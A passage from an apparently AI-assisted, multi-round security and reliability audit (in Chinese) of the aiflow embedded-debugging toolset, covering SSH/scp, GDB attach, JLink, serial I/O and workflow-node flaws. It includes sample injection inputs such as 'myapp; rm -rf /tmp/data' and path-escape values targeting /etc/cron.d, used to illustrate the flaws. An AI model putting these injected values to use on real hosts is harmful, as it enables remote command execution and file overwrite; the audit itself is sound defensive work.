`velxio` 的 commit 记录了 mtime 导致的共享构建目录污染：“a path whose content changes while its mtime stays in the past therefore keeps the object built from the old content, forever”。GCC 的注释也指出：“If an input file changes after being read but before the object is written, the next build will see an object newer than the input and will incorrectly decide that the object is up to date.”Buildroot 的方案是“storing some extra metadata per file, so that we can more easily detect modifications”。**与本项目比对**：`KeilAdapter` 的 `axf_updated` 依赖 mtime，在增量构建和文件系统时间精度有限（1 秒）的场景下可能误判。建议至少使用“日志 mtime + axf mtime + 日志内容”三元组，或记录构建前后的内容 digest（如果 `.axf` 不大，可以直接对比 sha256）。

**【外部参考 27｜`shell=True` + 用户可控输入 = 命令注入，应使用列表参数或 `shlex.quote`】**
safeguard.sh 的指南：“subprocess.run() are safe by default (shell=False) when given a list of arguments — the danger only appears when a developer sets shell=True and builds the command as a single interpolated string.”[reference:18]Python 官方文档：“the use of shell=True is strongly discouraged in cases... To safely use shell=True anyway, one must manually add the proper escaping and/or the proper quoting.”[reference:19]Semgrep 规则 B602 检测 `subprocess` + `shell=True` + 变量。[reference:20]**与本项目比对**：`CMakeAdapter` 的 `command` 分支使用 `shell=True` + `profile.build.command`，`SshDeployAdapter` 的 `mkdir`/`restart_cmd` 通过 `ssh remote <string>` 隐式经过远程 shell。两者都应改为列表参数（`ssh` 远程命令的列表形式需要服务端支持，或使用 `shlex.quote`）。

**【外部参考 28｜构建适配器的 `BuildResult` 应携带结构化错误/警告和 artifact 列表，修复循环依赖这些信息】**
`ai-mcu-auto-debug` 的适配器设计：`BuildAdapter` 定义 `build()`、`flash()`、`smoke_test()`、`collect_runtime_log()`，`BuildResult` 包含 `ok`、`command`、`stdout`、`stderr`、`returncode`、`errors`、`warnings`、`artifacts`[reference:21]。`RepairAdapter` 接收 `BuildResult` 和 attempt 次数，返回 `RepairResult`。**与本项目比对**：aiflow 的 `BuildAdapter` 只有 `build()`，没有 `flash()`/`smoke_test()`，`deploy` 是另一个独立的 adapter 体系。`BuildResult` 的 `data` 中携带 `adapter` 和 `artifact`，但没有结构化的 `errors`/`warnings` 列表（只有 `raw_tail`）。对于 `propose_fix` 依赖“编译错误”做修复的场景，**结构化错误解析**的缺失意味着 `analyze_crash` 节点必须从 `raw_tail` 中重新解析错误，增加了 LLM 的负担和不确定性。

---

## 【本轮验证清单更新】

| 原编号 | 状态 | 本轮证据 |
|---|---|---|
| R3-1（回滚只覆盖 apply_patch） | **证实，deploy 路径暴露** | `deploy_keil`/`deploy_ssh` 的副作用无补偿 |
| R5-5（非原子替换） | **在 scp 重现为结论 X** | `deploy_ssh` 直接 scp 到最终路径，无 temp+rename |
| R2-1（MCP 签名不匹配） | **扩展为结论 AB** | `mcp_server.deploy` 无 `artifact` 参数 |
| **新增 R6-1** | **`tool_name` 混叠（低）** | 派发器覆盖 `tool_name`，adapter 内部错误信息不一致 |
| **新增 R6-2** | **`shell=True` + `profile.build.command` 注入面（中高）** | `CMakeAdapter` 的 `command` 分支；policy 黑名单不覆盖分隔符 |
| **新增 R6-3** | **Keil 成功判定依赖 mtime + 旧日志（中高）** | `axf_updated` 为空时退化为信任 `returncode` 和日志文本 |
| **新增 R6-4** | **`-j0` 未文档化（低）** | `_invoke_uv4` 固定 `-j0`，无 `jobs` 配置 |
| **新增 R6-5** | **qmake 多 .pro 静默选第一个（中）** | `sorted(glob("*.pro"))[0]`，无 gate |
| **新增 R6-6** | **`target_dir` 远程命令注入（中高）** | `mkdir -p {target_dir}` / `scp remote:target_dir/` 未转义 |
| **新增 R6-7** | **`artifact` 语义不一致（中）** | ssh 依赖，keil 忽略，MCP 不暴露 |
| **新增 R6-8** | **`_ensure_adapter_loaded` 吞 ImportError（低）** | `except ModuleNotFoundError: pass` 不区分 adapter 文件不存在 vs 内部导入失败 |
| **新增 R6-9** | **`argv` 可包含 shell 解释器（中）** | `steps` 的 `argv[0]` 可以是 `sh`/`bash`，policy 不拦截 |

> **下轮优先请求**：`aiflow/nodes/` 目录（`classify_symptom` 节点、`apply_patch` 节点、`verify` 节点、`deploy` 节点）、`aiflow/tools/ssh.py`（验证 `scp_put` 的源路径校验和与 `deploy_ssh` 的一致性）、`aiflow/tools/debug_jlink.py`（adapter 抽象和副作用声明）。如果 `nodes/` 文件多，优先 `apply_patch` 节点（副作用补偿的关键）和 `classify_symptom` 节点（语义分类的节点级接线）。


---

# Round 7｜审计批次：硬件调试与远程交互工具（debug_jlink / debug_gdb / serial / core_dump / ssh / vision）

## 【文件列表】
- `aiflow/tools/debug_jlink.py`（JLink Commander 脚本执行与寄存器解析）
- `aiflow/tools/debug_gdb.py`（远程 GDB attach 与线程栈抓取）
- `aiflow/tools/serial.py`（串口读取、端口枚举、盲扫）
- `aiflow/tools/core_dump.py`（core dump 配置查询与 backtrace 提取）
- `aiflow/tools/ssh.py`（ssh_run / scp_put 远程交互）
- `aiflow/tools/vision.py`（多模态视觉分析）

> 本批是 aiflow 直接操作真实硬件与远程主机的工具层。发现一个**远程命令注入漏洞**（R7-1/结论 AD），以及多处“名义安全但实际可绕过”的校验缺口。

---

## 【认知更新】

### 更新 R6-6（`target_dir` 远程命令注入）：同源问题在 `gdb_attach` 中以更严重的形式重现——`bash -c '{script}'` 嵌套单引号 + `process_name` 未转义

`debug_gdb.gdb_attach`：
```python
pid_lookup = f'pgrep -f {process_name} | head -n 1'  # process_name 未转义
script = f"""
    PID=$({pid_lookup})
    ...
"""
r = ssh_run(profile_path, f"bash -c '{script}'", timeout=timeout)
```

**三层问题叠加**：
1. **`process_name` 未转义**：如果 `process_name` 是 `myapp; rm -rf /tmp/data`，`pgrep -f myapp; rm -rf /tmp/data | head -n 1` 会在远程 shell 中执行两个命令。`pgrep -f` 本身接受正则，但 `;` 是 shell 分隔符，`pgrep` 不会看到它，是外层 shell 解析的。
2. **`bash -c '{script}'` 的单引号嵌套**：`script` 中包含双引号（如 `echo "ERROR: Process ... not found"`），本身不含单引号；但 `process_name` 若含单引号（如 `it's`），`script` 中的 `pgrep -f it's` 会**提前关闭** `bash -c '...'` 的引用，后续内容被当作 shell 命令执行。
3. **`ssh_run` 的命令参数再次经过远程 shell**：`ssh_run` 执行 `["ssh", ..., host_str, command]`，`command` 是 `bash -c '{script}'`，最终远程 shell 会解析这个字符串。即使 `script` 没有单引号问题，`ssh` 的远程命令本身也是一个 shell 字符串。

**严重度：高。** 这是**真实的远程命令注入漏洞（CWE-78）**。`process_name` 来自 CC/用户，虽然 `policy.check` 对 `action="attach_gdb"` 有 `always_ask` 的默认档，但 `policy.scan_dangerous_patterns(command)` 只检查 `command` 字段（这里是 `f"gdb attach {process_name}"`），而 `process_name` 中的 `;`、`$()`、反引号**不会匹配已知危险模式**（`_DANGEROUS_PATTERNS` 中没有通用的 shell 分隔符规则）。

### 更新 R6-6（`target_dir` 未转义）：`scp_put` 的路径校验存在 `startswith` 前缀绕过——`/home/app` 会匹配 `/home/application`

`ssh.scp_put`：
```python
src_path = Path(local_src).resolve()
if not str(src_path).startswith(str(prof.root)):
    ...
tgt_dir = prof.deploy.target_dir
if not remote_dst.startswith(tgt_dir):
    ...
```

**`startswith` 是字符串前缀匹配，不是路径层级匹配**：
- 如果 `prof.root` 是 `/home/user/project`，`src_path` 是 `/home/user/project_backup/secret.txt`，`str(src_path).startswith(str(prof.root))` 返回 **True**，但 `secret.txt` 并不在项目内。
- 如果 `tgt_dir` 是 `/opt/app`，`remote_dst` 是 `/opt/application/evil.sh`，`startswith` 返回 True，但目标路径不在 `target_dir` 下。

外部参考 32 的路径安全实践指出：“Use `os.path.commonpath()` or `Path.is_relative_to()` for robust containment checks, not string `startswith()`.”（`Path.is_relative_to()` 在 Python 3.9+ 可用，aiflow 要求 3.10+，可以直接用）。

**严重度：高。** 这是一个**可直接利用的越界写入漏洞**：`scp_put` 的 `remote_dst` 如果以 `target_dir` 为前缀但实际逃逸（如 `/opt/app/../../etc/cron.d/evil`），会绕过校验。更隐蔽的是，`remote_dst` 完全由 CC 或用户控制，`profile.deploy.target_dir` 通常是 `/opt/dashboard` 这样的短字符串，`startswith` 误匹配的概率不低。

### 更新 R1-3（heartbeat 缺位）：`ssh_run` 的 `BatchMode=yes` 是正确的，但 `debug_jlink` 的 `subprocess.run` 没有 `start_new_session=True`，`-NoGui 1` 不能防止子进程成为孤儿

`debug_jlink.run_jlink_script`：
```python
p = subprocess.run(
    cmd, capture_output=True, text=True, timeout=timeout,
    cwd=str(script_p.parent),
    # ← 没有 start_new_session=True
)
```

`-NoGui 1` 确实防止了 JLink 弹出 GUI，但如果 JLink 内部启动了子进程（如 JLinkServer），`subprocess.run` 的超时只会终止**直接子进程**（JLink Commander），**JLinkServer 可能成为孤儿**。外部参考 30 明确指出：“subprocess.run() 或 Popen.wait(timeout=...) 的超时只会终止主进程，fork 出的子进程、后台服务不受影响”。标准做法是 `start_new_session=True` + 超时后 `os.killpg(os.getpgid(p.pid), SIGTERM)` 杀整个进程组。

**严重度：中高。** JLinkServer 孤儿进程会持续占用 USB/JTAG 探针，后续的 `debug_jlink` 调用可能因“探针已被占用”而失败，且用户/CC 无法从错误信息中看出是孤儿进程导致的。

### 新增 R7-1：`serial_read` 的 `timeout_sec` 是**名义超时**，实际阻塞时间与调用方预期存在偏差

`serial_read`：
```python
while time.time() - start < timeout_sec and len(buf) < max_bytes:
    chunk = ser.read(ser.in_waiting or 1)
    if chunk:
        buf.extend(chunk)
    else:
        time.sleep(0.05)
```

问题：
1. **`ser.read(1)` 在无数据时阻塞 `0.1` 秒**（`serial.Serial(..., timeout=0.1)`），然后 `time.sleep(0.05)`，所以每轮空读至少 `0.15` 秒。如果 `timeout_sec=5`，实际循环约 33 次，总耗时可能超过 5 秒。
2. **有数据时没有速率控制**：如果串口持续输出（如 MCU 的 printf 刷屏），`ser.in_waiting` 可能始终 >0，`ser.read(N)` 立即返回，循环会**快速填满 `max_bytes`**，但 `timeout_sec` 的检查只在每轮循环开头，**无法在数据流中“恰好”在 `timeout_sec` 截断**。如果 `max_bytes=8192` 且串口输出速率高，`serial_read` 会在远小于 `timeout_sec` 的时间内返回，而不是“读取 `timeout_sec` 秒的数据”。
3. **`ser.in_waiting or 1` 的语义**：如果 `in_waiting` 是 0，读 1 字节并阻塞 `timeout=0.1`；如果 `in_waiting` 是 N，读 N 字节。这在“有数据时”是高效的，但“无数据时”的 `read(1)` + `sleep(0.05)` 是**两段阻塞**的叠加。

**严重度：中。** 对于 MCU 启动日志采集（“等待启动打印”），这种偏差会导致漏读或超时误判。

### 新增 R7-2：`serial_read` 的 `except Exception` 把**端口被占用、权限不足、USB 拔出**等不同错误折叠为同一条 `env` 错误

```python
except Exception as e:
    return make_failure(
        "serial_read",
        errors=[{"type": "env", "message": f"serial read failed: {e}"}]
    )
```

`serial.Serial(port, ...)` 可能因以下原因失败：
- `SerialException: could not open port ... Permission denied` → 需要用户加入 `dialout` 组或使用 `sudo`；
- `SerialException: device reports readiness to read but returned no data` → USB 拔出或驱动问题；
- `ValueError: Port must be configured before it can be used` → 端口名错误；
- `OSError: [Errno 16] Device or resource busy` → 另一个进程（如 minicom）占用端口。

所有这些都被折叠为 `"type": "env"`，CC 看到 `env` 错误只能“告诉用户检查环境”，无法给出针对性的修复建议。**严重度：中。**

### 新增 R7-3：`sniff_serial_ports` 的 `except Exception: pass` 会静默吞掉**所有端口**的打开失败

```python
for port in ports:
    try:
        with serial.Serial(port, baudrate, timeout=0.1) as ser:
            ...
    except Exception:
        pass
```

如果 4 个串口都存在但全部因权限不足无法打开，`sniff_serial_ports` 返回 `{"ports": [...], "active_port": None, "details": []}`，**没有任何错误信息**。用户会以为“板子没有输出”，而实际是“串口打不开”。**严重度：中。**

### 新增 R7-4：`debug_jlink` 的 `get_default_script` 在 `jlink_device` 缺失时**回退到从 `.uvprojx` 读取 `<Device>`**，会静默产生一个 JLink 不认的设备名

```python
device = raw_debug.get("jlink_device")
if not device:
    keil = (prof.raw.get("build") or {}).get("keil") or {}
    proj = keil.get("project")
    if proj:
        device = _read_device_from_uvprojx(proj_path)
```

`PROGRESS.md` §2.3 明确记录：“Keil 靠专属 Pack 驱动识别全名，JLink 独立版不认 `HC32L110C4UA` 后缀。解决方案：在 `profile.debug.jlink_device` 显式指定通用内核（如 `Cortex-M0`）。”当前代码的“从 `.uvprojx` 读取 Device”回退，**正是会读到 `HC32L110C4UA` 这种 JLink 不认的全名**，然后 `device {device}` 会传给 JLink，JLink 报错。

**严重度：中高。** 这是 R1-7（`jlink_device` 差异泄漏）的代码级证实。

### 新增 R7-5：`debug_jlink.run_jlink_script` 的 `make_success` **不检查 `p.returncode`**

```python
return make_success(
    TOOL_NAME,
    data={
        "exit_code": p.returncode,
        "output": output.strip(),
        "parsed": parse_jlink_regs(output),
    },
    ...
)
```

`p.returncode` 被放在 `data` 中，但 `ToolResult.ok` 由 `status=SUCCESS` 决定，**不检查 `returncode`**。JLink Commander 的 `-ExitOnError 1` 会让它在第一个错误时退出，但 `run_jlink_script` 仍然返回 `make_success`。CC 看到 `ok=True, parsed={}`，可能会说“JLink 执行了但寄存器解析失败”，而实际是“JLink 根本没连上探针”。

**严重度：中高。** 这是结论 K（工具错误信息可恢复性）在硬件调试层的实例。

### 新增 R7-6：`core_dump.core_dump_backtrace` 的 `gdb_cmd` 使用 `f-string` 拼接 `exe`，`exe` 没有经过路径校验

```python
gdb_cmd = f'gdb -batch -ex "bt" -ex "info registers" -ex "quit" {exe} {core_path} 2>&1 | head -200'
re_cmd = f"readelf -n {core_path} 2>&1 | head -120"
```

`core_path` 经过 `_CORE_PATTERN_RE` 校验（只允许常规路径字符），但 `exe` 来自 `profile.raw["project"]["executable"]`，**没有校验**。如果 `exe` 包含 `;` 或 `$(...)`，会在远程 shell 中执行。

**严重度：中高。** 修复方向：对 `exe` 也做路径校验（或 `shlex.quote`），并考虑使用 `subprocess` 的 argv 列表而不是 shell 字符串（但 `ssh_run` 的远程命令本身是字符串，需要远程 shell 解析，所以 `shlex.quote` 是更实际的选择）。

### 新增 R7-7：`vision.analyze_image` 的 `evidence_quality` **完全信任 LLM 的自评**，代码不校验

```python
return {
    ...
    "evidence_quality": data.get("evidence_quality", "inconclusive"),
    ...
}
```

`data.get("evidence_quality", "inconclusive")` 只做默认值兜底，**不校验值是否在 `{"conclusive", "suggestive", "inconclusive"}` 中**，也不校验“如果 `image_kind` 是 `oscilloscope` 且问题涉及计数/毛刺，则不能是 `conclusive`”。`VISION.md` §2 明确说“数时钟个数、判断毛刺、精确测量 → 低置信，只给 `suggestive` / `inconclusive`，不作自动决策依据”，但代码没有 enforcement。

**严重度：中。** 修复方向：在 `analyze_image` 返回前，对 `evidence_quality` 做**后置校验**：如果 `image_kind` 是 `oscilloscope` 且 `question` 包含“频率/周期/时钟/毛刺”等关键词，强制降级为 `suggestive`（或至少附加 `warning`）。这与 R4-4（`validate_answer` 未接线）同源：**定义了 schema 但不执行**。

### 新增 R7-8：`ssh_run` 的 `warnings.append("Policy asked for confirmation but stage 1 allows it")`——`decision.action == "ask"` 时仍然执行

```python
warnings = []
if decision.action == "ask":
    warnings.append(f"Policy asked for confirmation but stage 1 allows it. mode={decision.mode}")
...
rc, out, err = _run_cmd(cmd, timeout=timeout)
```

`policy.check` 返回 `action="ask"`（如 `always_ask` 或 `ask_once_then_allow` 未批准），`ssh_run` **不阻止执行**，只是附加一个 warning。这意味着 `policy` 的 `ask` 档在 `ssh_run` 路径上是**名义存在的**——用户没有确认，命令已经执行了。`README.md` §6.2 的 `always_ask` 语义是“每次询问”，`ssh_run` 的行为是“每次执行，附加 warning”。

**严重度：中高。** 这是安全模型的**行为缺口**。修复方向：`if decision.action == "ask": return make_failure(..., errors=[{"type": "policy_denied", "message": "ssh_run requires confirmation"}])`，或者让 `ssh_run` 接受一个 `confirmed: bool` 参数（但这需要 MCP 层的 gate 支持，当前 `gate.py` 的 `validate_answer` 和 `runner.submit_gate` 没有为 `ssh_run` 设计 gate）。

---

## 【最新结论】

### 结论 AD（高）：`gdb_attach` 构造的 `bash -c '{script}'` 远程命令存在**命令注入漏洞（CWE-78）**

`process_name` 直接拼入 `pgrep -f {process_name}`，再被 `bash -c '{script}'` 包裹，最后通过 `ssh remote <string>` 执行。三层 shell 解析意味着 `;`、`$()`、反引号、单引号都能逃逸。外部参考 29 的 CWE-78 修复实践是“用 stdin/argv 传递输入，而不是拼入脚本字符串”。**严重度：高。** 虽然 `attach_gdb` 默认是 `always_ask`，但 `policy.scan_dangerous_patterns` 不覆盖通用的 shell 分隔符，`ask` 在 `ssh_run` 中又被绕过（R7-8），所以注入是**可实际触发的**。

### 结论 AE（高）：`scp_put` 的 `startswith` 路径校验可被前缀绕过

`str(src_path).startswith(str(prof.root))` 和 `remote_dst.startswith(tgt_dir)` 都是字符串前缀匹配，不是路径层级匹配（`/home/app` 匹配 `/home/application`）。外部参考 32 的标准是 `Path.is_relative_to()` 或 `os.path.commonpath()`。**严重度：高。** `remote_dst` 由 CC/用户控制，`target_dir` 通常较短，误匹配概率不低。

### 结论 AF（中高）：`debug_jlink` 不检查 `returncode`，JLink 失败时仍返回 `ok=True`

`make_success` 无条件返回，`exit_code` 只放在 `data` 中。结合 R7-4（`jlink_device` 回退到不可靠的 `.uvprojx` `<Device>`），JLink 失败的常见场景（设备名不认）会静默返回“成功但无解析输出”。**严重度：中高。**

### 结论 AG（中高）：`ssh_run` 对 `policy.action == "ask"` 不阻止执行，`always_ask` 档在 SSH 路径上是名义存在的

`policy` 的 `ask` 返回被降级为 warning，命令仍然执行。`README.md` §6.2 的 `always_ask` 语义是“每次询问”，代码行为是“每次执行”。**严重度：中高。** 这是安全模型的行为缺口，与 R4-4（`validate_answer` 未接线）、R7-5（`returncode` 未检查）同属“契约定义但未执行”的模式。

### 结论 AH（中）：`serial_read` 的时序语义与调用方预期存在偏差，且错误分类过粗

`ser.read(1)` + `sleep(0.05)` 的叠加使空读周期约 `0.15` 秒，数据量大时可能远早于 `timeout_sec` 返回；`except Exception` 把所有串口错误折叠为 `env`。外部参考 31 建议 reader thread + queue。**严重度：中。**

### 结论 AI（中）：`debug_jlink` 的 `subprocess.run` 缺少 `start_new_session=True`，JLinkServer 可能成为孤儿进程并占用探针

`-NoGui 1` 只防止 GUI，不防止子进程孤儿化。外部参考 30 的进程组清理实践是 `start_new_session=True` + `os.killpg`。**严重度：中。**

---

## 【外部参考】

**【外部参考 29｜GDB 命令注入（CWE-78）：不要将用户输入拼入 GDB 脚本或 shell 命令】**
Raptor 项目的 CWE-78 修复将“`run < '{input_file}'`”改为“通过 subprocess stdin 传递输入”，因为“GDB's parser interprets shell metacharacters”。GDB 的 `-ex` 和脚本中的路径如果包含 shell 元字符，可能被 GDB 内部的 shell 调用（如 `run < file`）或外层 shell 解析。**与本项目比对**：`gdb_attach` 的 `process_name` 被拼入 `pgrep -f {process_name}`，再被 `bash -c` 和 `ssh` 解析，是**三层 shell 注入面**。修复方向：使用 `shlex.quote(process_name)`，或通过 `bash -c '...' -- process_name` 的 `$1` 传递，或改用 `ssh host -- gdb ...` 的 argv 形式。

**【外部参考 30｜subprocess 超时必须杀整个进程组，`start_new_session=True` + `os.killpg` 是标准模式】**
“subprocess.run() 的超时只会终止主进程，fork 出的子进程、后台服务不受影响”。标准修复：`start_new_session=True`（Linux `setsid()`，Windows `CREATE_NEW_PROCESS_GROUP`），超时后 `os.killpg(os.getpgid(proc.pid), signal.SIGTERM)`，等待后 `SIGKILL`。**与本项目比对**：`debug_jlink.run_jlink_script` 没有 `start_new_session=True`，JLinkServer 可能成为孤儿。`CMakeAdapter` 的 `subprocess.run` 有 `start_new_session=True`，但没有在超时时 `killpg`（只有 `TimeoutExpired` 捕获）。建议在 `run_jlink_script` 中添加 `start_new_session=True` 和 `killpg` 清理。

**【外部参考 31｜PySerial 的非阻塞读取应使用 reader thread + queue，而不是主线程轮询】**
“Serial I/O blocks your main thread... use a queue.Queue between the reader thread (producer) and your processing code (consumer)”。同步阻塞 API 的轮询（`read(1)` + `sleep`）会导致时序不精确和 CPU 空转。**与本项目比对**：`serial_read` 和 `sniff_serial_ports` 都在主线程中轮询，`timeout_sec` 的语义不精确。建议用 `serial.threaded.ReaderThread` 或独立线程 + `queue.Queue`，主线程 `queue.get(timeout=timeout_sec)`。

**【外部参考 32｜路径包含校验必须用 `Path.is_relative_to()`，不能用 `startswith()`】**
Python 3.9+ 的 `Path.is_relative_to()` 按路径组件比较，`/home/app` 不会匹配 `/home/application`。`startswith()` 是字符串前缀，存在经典的前缀绕过。**与本项目比对**：`scp_put` 的两处 `startswith` 都可被绕过。aiflow 要求 Python 3.10+，`Path.is_relative_to()` 可用。修复方向：`src_path.is_relative_to(prof.root)` 和 `Path(remote_dst).is_relative_to(tgt_dir)`（但 `remote_dst` 是远程路径，本地 `Path` 解析可能不准确，至少应该用 `posixpath` 或 `PurePosixPath` 做组件级比较）。

**【外部参考 33｜Keil/JLink 自动化：构建成功后应返回结构化产物路径供下游 flash 使用】**
`embeddedskills/keil` 的 SKILL 设计：“构建成功后优先使用返回的 flash_file / debug_file 与 jlink/openocd 串联”。**与本项目比对**：`build_keil` 返回的 `data` 中有 `axf` 路径，但 `deploy_keil` 不使用它（直接用 `build.keil.project` 重新 flash）。`debug_jlink` 也没有从 `build_keil` 的产物中获取设备信息，而是回退到 `.uvprojx` 的 `<Device>`。这形成了一个**信息断裂**：build 产出了 `.axf` 和设备信息，deploy/debug 却各自重新推断。建议在 `profile` 或 `task state` 中传递 build 的产物路径，减少重复推断。

---

## 【本轮验证清单更新】

| 原编号 | 状态 | 本轮证据 |
|---|---|---|
| R6-6（远程命令注入） | **升级为结论 AD（gdb_attach）** | `bash -c '{script}'` + `process_name` 未转义 |
| R1-7（jlink_device 差异泄漏） | **代码级证实** | `get_default_script` 回退到 `.uvprojx` 的 `<Device>`，可能不被 JLink 识别 |
| R7-1（serial 时序偏差） | **新增，结论 AH** | `read(1)` + `sleep(0.05)` 叠加 |
| R7-2（serial 错误折叠） | **新增，结论 AH 的一部分** | `except Exception` 折叠错误 |
| R7-3（sniff 吞异常） | **新增，中** | `except Exception: pass` |
| R7-4（jlink_device 回退） | **新增，结论 AF 的一部分** | `get_default_script` 回退到不可靠 Device |
| R7-5（JLink returncode 未检查） | **新增，结论 AF** | `make_success` 无条件返回 |
| R7-6（core_dump exe 未校验） | **新增，中高** | `gdb_cmd` 的 `exe` 未经过 `_CORE_PATTERN_RE` |
| R7-7（vision evidence_quality 未校验） | **新增，中** | `data.get("evidence_quality", ...)` 无后置校验 |
| R7-8（ssh_run 忽略 ask） | **新增，结论 AG** | `decision.action == "ask"` 只加 warning，不阻止执行 |
| R7-9（JLink 子进程孤儿） | **新增，结论 AI** | `subprocess.run` 无 `start_new_session` |
| R7-10（scp_put 前缀绕过） | **新增，结论 AE** | `startswith` 非路径层级匹配 |

> **下轮优先请求**：`aiflow/nodes/` 目录（`apply_patch` 节点、`classify_symptom` 节点、`verify` 节点、`collect_physical` 节点），以及 `aiflow/tools/measurement.py`（物理测量记录工具）、`aiflow/core/registry.py`（adapter 注册与解析）。如果 `nodes/` 文件多，优先 `apply_patch` 节点（副作用补偿的关键）和 `classify_symptom` 节点（语义分类的节点级接线）。


---

# Round 8｜审计批次：工作流节点层（debug_crash / mcu / physical / qt_debug / git_merge nodes + skill prompts）

## 【文件列表】
- `aiflow/nodes/debug_crash_nodes.py`（collect_evidence / analyze_crash / review_gate / verify）
- `aiflow/nodes/mcu_nodes.py`（generate_breakpoint_script / user_execute_script）
- `aiflow/nodes/physical_nodes.py`（collect_physical）
- `aiflow/nodes/qt_debug_nodes.py`（retrieve_context / apply_patch / build_x86 / build_cross / propose_fix / deploy / summarize / locate / review_diff）
- `aiflow/nodes/git_merge_nodes.py`（preflight / conflict_detect / conflict_summary / strategy_gate / apply_strategy / verify_clean / push_gate / push）
- `skills/analyze_crash/prompt.md`
- `skills/classify_symptom/prompt.md`
- `skills/propose_fix/prompt.md`

> 本轮是工作流的**执行单元**。发现多处“节点级实现与架构承诺”的错位，其中 R8-2（apply_patch 失败不恢复备份）、R8-3（retry 计数串扰）、R8-4（snippets 永远为空）是直接导致闭环不可靠的结构性缺陷。

---

## 【认知更新】

### 更新 R3-6（token_used 空壳）：**部分修正**——`analyze_crash` 和 `propose_fix` 已接 `token_used_delta`，但 `generate_breakpoint_script` 和 `collect_physical` **未接**

`debug_crash_nodes.node_analyze_crash`：
```python
if tokens_used > 0:
    state.update_task(db_path, task_id, token_used_delta=tokens_used)
```

`qt_debug_nodes.node_propose_fix`：
```python
if tokens > 0 and db_path and task_id:
    state.update_task(db_path, task_id, token_used_delta=tokens)
```

**这两处是 R3-6 的部分修复**。但 `mcu_nodes.node_generate_breakpoint_script` 返回 `breakpoint_script.tokens_used`，`physical_nodes.node_collect_physical` 返回 `collect_physical.tokens_used`，**两者都没有调用 `state.update_task(..., token_used_delta=...)`**。`generate_jlink_script` 和 `analyze_image` 的 token 消耗不会进入 `tasks.token_used`，`g-token-budget` gate 的判定仍然会遗漏这两条路径。**结论 G 从“完全空壳”降级为“半接线”，严重度从高降为中。**

### 更新 R3-1 / 结论 F（副作用幂等）：**`apply_patch` 失败时不恢复备份，非 Git 部分失败会留下脏工作区**

`qt_debug_nodes.node_apply_patch` 在应用前生成了 `_backup_files` 并写入 `applied_patch.backup_dir` / `backup_manifest`，但**只在成功返回时**才把这两个字段放进 `applied_patch`。失败路径（`git apply --check` 失败、`git apply` 失败、`apply_unified_diff` 失败）返回的是：

```python
return {
    "_retry_from": "propose_fix",
    "applied_patch": {"ok": False, "reason": "...", "artifact": str(patch_path)},
}
```

**没有 `backup_dir` 和 `backup_manifest`**。而 `runner._apply_retry` 中的 `_restore_applied_backup` 的开头是：

```python
ap = merged.get("applied_patch") or {}
if not ap.get("ok"):
    return  # ← 失败时直接返回，不恢复
```

**两层保护叠加，导致失败时备份永远不会被恢复**。对于 `git apply --check` 失败，文件尚未被修改，不恢复无妨；但对于 **`git apply` 执行中途失败**（如磁盘满、权限问题、部分文件被锁），文件可能已被部分修改；对于**非 Git 环境的 `apply_unified_diff`**，之前已分析过它是逐文件写入的，部分失败会留下脏文件。这两种情况下，`_retry_from: propose_fix` 会让工作流继续生成新 patch，而工作区带着上一轮的部分修改——新 patch 可能基于脏文件应用失败，或者更糟，产生**语义错误的合并**。

**严重度：高。** 这是结论 F（副作用幂等）在 apply_patch 节点上的具体化。修复方向：失败路径也应返回 `backup_dir` 和 `backup_manifest`，并且 `_restore_applied_backup` 不应以 `ok` 为唯一门槛——应该引入 `applied_patch.side_effects_started: bool`（在 `git apply` / `apply_unified_diff` 调用前置为 True），`_restore_applied_backup` 检查这个标志而不是 `ok`。

### 更新 R1-2（checkpoint 形似神不似）：**`verify` 与 `build_cross` 共用 `retry_counts["propose_fix"]`，重试机会互相消耗**

`debug_crash_nodes.node_verify`：
```python
retry_counts = state_dict.get("retry_counts", {}) or {}
already = int(retry_counts.get("propose_fix", 0))
max_retries = int(params.get("verify_max_retries", 2))
if already < max_retries:
    ...
```

`qt_debug_nodes.node_build_cross`：
```python
return {
    "_retry_from": "propose_fix",
    "max_retries": int(params.get("build_max_retries", 3)),
    ...
}
```

`runner._apply_retry` 的实现是：
```python
counts = dict(merged.get("retry_counts", {}))
cnt = counts.get(target, 0) + 1
if cnt > max_retries:
    raise RuntimeError(...)
counts[target] = cnt
```

`target` 是 `"propose_fix"`。**`verify` 和 `build_cross` 都回退到 `propose_fix`，共享同一个计数器**。场景：build_cross 失败 2 次（`retry_counts["propose_fix"]=2`），第三次 build 成功，进入 verify，verify 失败。此时 `verify` 读 `already=2`，`max_retries=2`，`already < max_retries` 为 False，**直接进 gate，没有重试机会**。用户看到的是“验证失败，自动重试已用尽 2 次”，但实际上 verify 一次都没重试过。

**严重度：高。** 这是 R1-2（checkpoint 语义）在 retry 计数上的具体化。修复方向：`retry_counts` 的 key 应该是 `(node_name, reason)` 或 `(node_name, retry_kind)`，而不是单纯的 `node_name`。或者 `verify` 使用独立的 `retry_counts["verify"]`，与 `build_cross` 的 `retry_counts["propose_fix"]` 隔离。

### 新增 R8-1：`generate_breakpoint_script` 的 `snippets` **永远是空字符串**——`retrieved` 中不存在 `text` 或 `snippets_text` 键

`mcu_nodes.node_generate_breakpoint_script`：
```python
retrieved = state_dict.get("retrieved", {}) or {}
snippets = retrieved.get("text") or retrieved.get("snippets_text") or ""
```

但 `qt_debug_nodes.node_retrieve_context` 返回的是：
```python
return {"retrieved": {"ok": True, "count": ..., "tokens": ..., "results": r.data["results"]}}
```

**`retrieved` 中没有 `text` 或 `snippets_text`**。`snippets` 永远是空字符串，`generate_jlink_script` 收到的 `code_snippets=""`。LLM 生成 JLink 脚本时**看不到任何代码上下文**，只能凭 symptom 和 hypothesis 猜。这与 `VISION.md` “懂硬件、懂系统的无痕增强 Agent”的承诺不符——一个看不到代码的 JLink 脚本生成器，质量上限很低。

**严重度：中高。** 修复方向：`snippets` 应该从 `retrieved["results"]` 中拼接 `snippet` 字段（与 `propose_fix` 节点的做法一致），或者直接把 `results` 作为结构化的代码上下文传给 `generate_jlink_script`。

### 新增 R8-2：`user_execute_script` 的 JLink 自动执行在 Linux 主机上**几乎必然失败**——目标探针在 Windows，`_find_jlink_exe` 找不到 Windows 的 `JLink.exe`

`mcu_nodes.node_user_execute_script`：
```python
r = run_jlink_script(profile_path, bp.get("path"), timeout=30)
if r.ok and "Error" not in r.data.get("output", ""):
    return {"user_execute_script": {"ok": True, "output": ..., "auto_executed": True}}
elif not r.ok and "not found" in str(r.errors).lower():
    pass  # 降级到人工
```

